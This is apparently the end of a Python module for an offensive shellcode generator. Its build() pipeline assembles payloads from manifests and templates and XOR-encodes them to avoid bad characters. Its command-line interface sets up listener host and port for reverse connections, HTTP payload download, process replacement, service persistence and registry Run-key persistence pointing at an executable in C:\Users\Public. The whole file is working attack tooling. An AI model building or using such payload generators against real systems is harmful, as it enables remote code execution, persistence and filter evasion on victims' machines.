    template_name: str | None = None,
    config: TemplateConfig | None = None,
    out_dir: str = "emitter_out",
    assemble: bool = True,
    encode: bool = False,
    raw: bool = False,
    extra_badchars: set[int] | None = None,
) -> BuildResult:
    """Run the full build pipeline. Returns a BuildResult.

    When *encode* is True and the assembled payload contains badchar
    violations, the XOR encoder is invoked automatically.  The raw
    (unencoded) shellcode is still available in *shellcode_bytes*; the
    encoded output goes into *encoded_bytes*.

    When *raw* is True, inline badchar avoidance is skipped during code
    generation (no XOR-mask pairs for immediates, no safe_* indirection).
    The manifest badchars are still recorded for post-assembly validation
    and XOR encoding. Use ``--raw --encode`` to produce the smallest
    shellcode with a whole-payload XOR wrapper.

    *extra_badchars*, when provided, is merged into the manifest's
    declared bad characters before the build begins.
    """
    from .scanner import scan
    from .xor_encoder import xor_encode

    manifest = load_manifest(manifest_path)
    if extra_badchars:
        manifest.badchars |= extra_badchars
    target = manifest.target
    if target.os is TargetOS.LINUX:
        from .build_linux_x64 import build_linux_x64 as _build_linux_x64
        return _build_linux_x64(
            manifest_path, template_name=template_name,
            config=config, out_dir=out_dir, assemble=assemble,
            extra_badchars=extra_badchars,
        )
    if target.os is TargetOS.MACOS:
        from .build_macos_x64 import build_macos_x64 as _build_macos_x64
        return _build_macos_x64(
            manifest_path, template_name=template_name,
            config=config, out_dir=out_dir, assemble=assemble,
            extra_badchars=extra_badchars,
        )
    if target.arch is Arch.X64:
        from .build_x64 import build_x64 as _build_x64
        return _build_x64(
            manifest_path, template_name=template_name,
            config=config, out_dir=out_dir, assemble=assemble,
            encode=encode, raw=raw, extra_badchars=extra_badchars,
        )
    config = config or TemplateConfig()
    config.target = target
    config.arch = target.arch.value
    manifest_badchars = manifest.badchars
    config.badchars = set() if raw else manifest.badchars
    manifest = _apply_config_overrides(manifest, config)

    effective_template = template_name or manifest.template
    template = _load_template(effective_template) if effective_template else None
    extra_structs: list[str] | None = None
    if template is not None:
        manifest = _merge_template_requirements(manifest, template, config)
        from emitrion.workflow.reference import WorkflowTemplate
        if isinstance(template, WorkflowTemplate):
            extra_structs = list(template.probe_structs(config).values())
    layout = build_layout(manifest, extra_structs=extra_structs)
    asm = compose_asm(manifest, layout, manifest_path, template, config)

    raw: bytes | None = None
    assembler: str | None = None
    asm_errors: list[str] = []
    badchar_violations: list[tuple[int, int]] = []
    encoded_bytes: bytes | None = None
    encoder_report: str | None = None

    nasm_listing: str | None = None
    symbol_map_json: str | None = None
    symbol_map_txt: str | None = None

    if assemble:
        asm_result = _assemble_aligned(asm, manifest_badchars)
        raw = asm_result.raw
        assembler = asm_result.assembler
        asm = asm_result.asm
        asm_errors = asm_result.errors
        nasm_listing = asm_result.nasm_listing
        if raw and nasm_listing:
            from .symbol_map import build_symbol_map
            smap = build_symbol_map(
                nasm_listing, raw,
                architecture="x86",
                assembler_version=_get_nasm_version(),
            )
            symbol_map_json = smap.to_json()
            symbol_map_txt = smap.to_text()
        if raw:
            scan_result = scan(raw, manifest_badchars)
            # Record raw-payload badchar violations separately from assembler
            # errors so the CLI can report validation status distinctly from
            # generation status.
            badchar_violations = [(v.offset, v.value) for v in scan_result.violations]
            if not scan_result.clean:
                if encode:
                    enc = xor_encode(raw, manifest_badchars)
                    encoder_report = enc.diagnostics
                    if enc.success:
                        encoded_bytes = enc.encoded
                    else:
                        asm_errors = (asm_errors or []) + [
                            f"[!] Encoding failed: {enc.diagnostics}"
                        ]

    contract_md = emit_full_contract_md(
        manifest, layout, template, config,
        shellcode_size=len(raw) if raw else None,
    )

    import json as _json
    _sym_names: set[str] | None = None
    _bin_sha: str | None = None
    _bin_size: int | None = len(raw) if raw else None
    if symbol_map_json:
        _smap = _json.loads(symbol_map_json)
        _sym_names = {s["name"] for s in _smap.get("symbols", [])}
        _bin_sha = _smap.get("binary_sha256")
        if _bin_size is None:
            _bin_size = _smap.get("binary_size")
    slot_names = {s.name for s in layout.all_slots()}
    struct_slots = [s.name for s in layout.slots_by_category("structure")]
    checkpoints_json = generate_checkpoints_json(
        arch="x86",
        frame_size=layout.frame_size,
        binary_sha256=_bin_sha,
        binary_size=_bin_size,
        symbol_names=_sym_names,
        slot_names=slot_names,
        structure_slots=struct_slots,
    )

    return BuildResult(
        manifest_path=manifest_path,
        asm=asm,
        contract_md=contract_md,
        shellcode_bytes=raw,
        hex_str=_bytes_to_hex_str(raw) if raw else None,
        py_bytes=_bytes_to_py(raw) if raw else None,
        c_array=_bytes_to_c(raw) if raw else None,
        test_harness=_generate_test_harness(len(raw)) if raw else None,
        debug_runner=_generate_debug_runner(asm),
        code_snippet=_generate_code_snippet(asm),
        layout=layout,
        stack_layout_json=serialize_stack_layout(layout, "x86"),
        checkpoints_json=checkpoints_json,
        assembler=assembler,
        asm_errors=asm_errors if asm_errors else None,
        badchar_violations=badchar_violations if badchar_violations else None,
        nasm_listing=nasm_listing,
        symbol_map_json=symbol_map_json,
        symbol_map_txt=symbol_map_txt,
        encoded_bytes=encoded_bytes,
        encoder_report=encoder_report,
        xor_wrapper=_generate_xor_wrapper("x86", manifest_badchars),
    )




# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------


def main() -> None:
    parser = argparse.ArgumentParser(
        description="emitter-v1: manifest -> assembly + contract",
    )
    parser.add_argument("manifest", help="Path to manifest YAML file")
    parser.add_argument(
        "--template",
        choices=sorted(CANONICAL_TEMPLATES),
    )
    parser.add_argument("--out", default="emitter_out", help="Output directory")
    parser.add_argument("--lhost", default=None, metavar="IP|IFACE",
                        help="Listener/server IP or interface (e.g. tun0). "
                             "Auto-extracted from --url for http_download.")
    parser.add_argument("--lport", type=int, default=None,
                        help="Listener/server port. "
                             "Auto-extracted from --url for http_download.")
    parser.add_argument("--command", default=None)
    parser.add_argument("--src", default=None)
    parser.add_argument("--dst", default=None)
    parser.add_argument("--process-name", default=None,
                        help="Target process name for process_replace template")
    parser.add_argument("--service-name", default=None,
                        help="Service name for service_persist template")
    parser.add_argument("--url", default=None, help="URL for http_download template")
    parser.add_argument("--path-prefix", default=None,
                        help=r"Path prefix for userdir templates (e.g. C:\Users\)")
    parser.add_argument("--path-suffix", default=None,
                        help=r"Path suffix for userdir templates (e.g. \Desktop\payload.exe)")
    parser.add_argument("--reg-key-path", default=None,
                        help=r"Registry key path for persistence (e.g. Software\Microsoft\Windows\CurrentVersion\Run)")
    parser.add_argument("--reg-value-name", default=None,
                        help="Registry value name for persistence")
    parser.add_argument("--exe-path", default=None,
                        help=r"Executable path for registry persistence (e.g. C:\Users\Public\payload.exe)")
    parser.add_argument("--payload-file", default=None, metavar="PATH",
                        help="Local file being served; sets VirtualAlloc size "
                             "to match (rounded up to page boundary)")
    parser.add_argument("--no-assemble", action="store_true")
    parser.add_argument(
        "--encode", action="store_true",
        help="Apply XOR encoding when badchar violations are detected",
    )
    parser.add_argument(
        "--raw", action="store_true",
        help="Skip inline badchar avoidance (smallest shellcode). "
             "Combine with --encode for whole-payload XOR encoding.",
    )
    parser.add_argument(
        "--badchars", default=None, metavar="HEX,...",
        help="Comma-separated hex bytes to add to the manifest badchars "
             "(e.g. 00,0a,0d,20,25)",
    )
    parser.add_argument(
        "--compact", action="store_true",
        help="Optimize for size: drop forwarded-export check, remove "
             "trampolines, use rep stosd for struct zeroing, skip error "
             "branches in workflows, simplify kernel32 detection.",
    )
    parser.add_argument(
        "--exit-strategy",
        choices=["exit_process", "terminate_process", "thread_only"],
        default="exit_process",
        help="How the shellcode exits: exit_process (default), "
             "terminate_process (uses pseudo-handle), or thread_only (hang).",
    )

    args = parser.parse_args()

    lhost = _resolve_lhost(args.lhost) if args.lhost else None
    lport = args.lport

    url_path = None
    if args.url is not None:
        from urllib.parse import urlparse
        parsed = urlparse(args.url)
        if lhost is None and parsed.hostname:
            lhost = parsed.hostname
        if lport is None and parsed.port:
            lport = parsed.port
        url_path = parsed.path or "/"

    if lhost is None:
        lhost = "127.0.0.1"
    if lport is None:
        lport = 4444

    alloc_size = None
    if args.payload_file is not None:
        import os
        fsize = os.path.getsize(args.payload_file)
        page = 0x1000
        alloc_size = ((fsize + page - 1) // page) * page
        if alloc_size == 0:
            alloc_size = page
        print(f"[+] Payload file: {args.payload_file} ({fsize} bytes)")
        print(f"[+] Alloc size:   0x{alloc_size:x} ({alloc_size} bytes)")

    config = TemplateConfig(
        lhost=lhost,
        lport=lport,
        command=args.command,
        src_path=args.src,
        dst_path=args.dst,
        url=args.url,
        url_path=url_path,
        alloc_size=alloc_size,
        path_prefix=args.path_prefix,
        path_suffix=args.path_suffix,
        reg_key_path=args.reg_key_path,
        reg_value_name=args.reg_value_name,
        exe_path=args.exe_path,
        process_name=args.process_name,
        service_name=args.service_name,
        exit_strategy=args.exit_strategy,
        compact=args.compact,
    )

    extra_badchars: set[int] | None = None
    if args.badchars:
        extra_badchars = set()
        for token in args.badchars.split(","):
            token = token.strip()
            if token:
                extra_badchars.add(int(token, 16))

    result = build(
        args.manifest,
        template_name=args.template,
        config=config,
        out_dir=args.out,
        assemble=not args.no_assemble,
        encode=args.encode,
        raw=args.raw,
        extra_badchars=extra_badchars,
    )
    write_outputs(result, args.out)

    # -- Generation: artifacts are written regardless of validation outcome.
    print("[*] Generation:")
    print(f"[+] Generated: {args.out}/asm/generated.asm")
    print(f"[+] Debug:     {args.out}/asm/debug_runner.py")
    print(f"[+] Snippet:   {args.out}/asm/code_snippet.py")
    print(f"[+] Contract:  {args.out}/Documentation/contract.md")
    if result.shellcode_bytes:
        print(f"[+] Assembler: {result.assembler}")
        print(f"[+] Shellcode: {len(result.shellcode_bytes)} bytes (raw)")
        print(f"[+] Hex:       {args.out}/bin/shellcode.{{bin,hex,py,c}}")
        print(f"[+] Harness:   {args.out}/bin/test_harness.py")
        if result.symbol_map_json:
            print(f"[+] Symbols:   {args.out}/asm/symbols.{{json,txt}}")
            print(f"[+] Listing:   {args.out}/asm/listing.lst")
        if result.stack_layout_json:
            print(f"[+] Stack:     {args.out}/asm/stack_layout.json")
        if result.checkpoints_json:
            print(f"[+] Evidence:  {args.out}/asm/checkpoints.json")
        if result.encoded_bytes:
            print(f"[+] Encoded:   {len(result.encoded_bytes)} bytes (XOR)")
            print(f"[+] Encoded:   {args.out}/bin/shellcode_encoded.{{bin,hex,py,c}}")
        if result.encoder_report:
            print(f"[+] Report:    {args.out}/Documentation/encoder_report.txt")
    else:
        # No bytes produced: this is a generation failure, not a validation one.
        if result.asm_errors:
            print("[!] Generation: assembly FAILED", file=sys.stderr)
            for err in result.asm_errors:
                print(f"    {err}", file=sys.stderr)
            sys.exit(1)
        if not args.no_assemble:
            print("[!] Generation: assembly requested but no assembler available",
                  file=sys.stderr)
            sys.exit(1)
        print("[*] Assembly skipped (--no-assemble)")
        if result.stack_layout_json:
            print(f"[+] Stack:     {args.out}/asm/stack_layout.json")
        if result.checkpoints_json:
            print(f"[+] Evidence:  {args.out}/asm/checkpoints.json")

    # -- Validation: a distinct phase. Generation can succeed while the payload
    # fails its badchar constraint; the two states are reported unambiguously.
    print("[*] Validation:")
    if result.shellcode_bytes is None:
        print("    SKIPPED: no binary assembled, badchar constraint not verified")
        print("    (generation succeeded; run with an assembler to validate)")
        return
    if result.asm_errors:
        # e.g. XOR-encode requested but failed.
        for err in result.asm_errors:
            print(f"    {err}", file=sys.stderr)
        sys.exit(1)
    if result.encoded_bytes:
        print(f"    PASS: raw payload carries badchars by design; delivered "
              f"XOR-encoded ({len(result.encoded_bytes)} bytes), wrapper decodes "
              f"at runtime")
        return
    if result.badchar_violations:
        n = len(result.badchar_violations)
        size = len(result.shellcode_bytes)
        print(f"[!] FAILED: {n} badchar violation(s) in {size} assembled bytes",
              file=sys.stderr)
        for offset, value in result.badchar_violations[:16]:
            ctx = result.shellcode_bytes[max(0, offset - 2):offset + 3].hex()
            print(f"    0x{value:02x} at offset {offset} (context: {ctx})",
                  file=sys.stderr)
        if n > 16:
            print(f"    ... and {n - 16} more", file=sys.stderr)
        print("    Artifacts retained above for inspection.", file=sys.stderr)
        sys.exit(2)
    print(f"    PASS: 0 badchars in {len(result.shellcode_bytes)} assembled bytes")


if __name__ == "__main__":
    main()
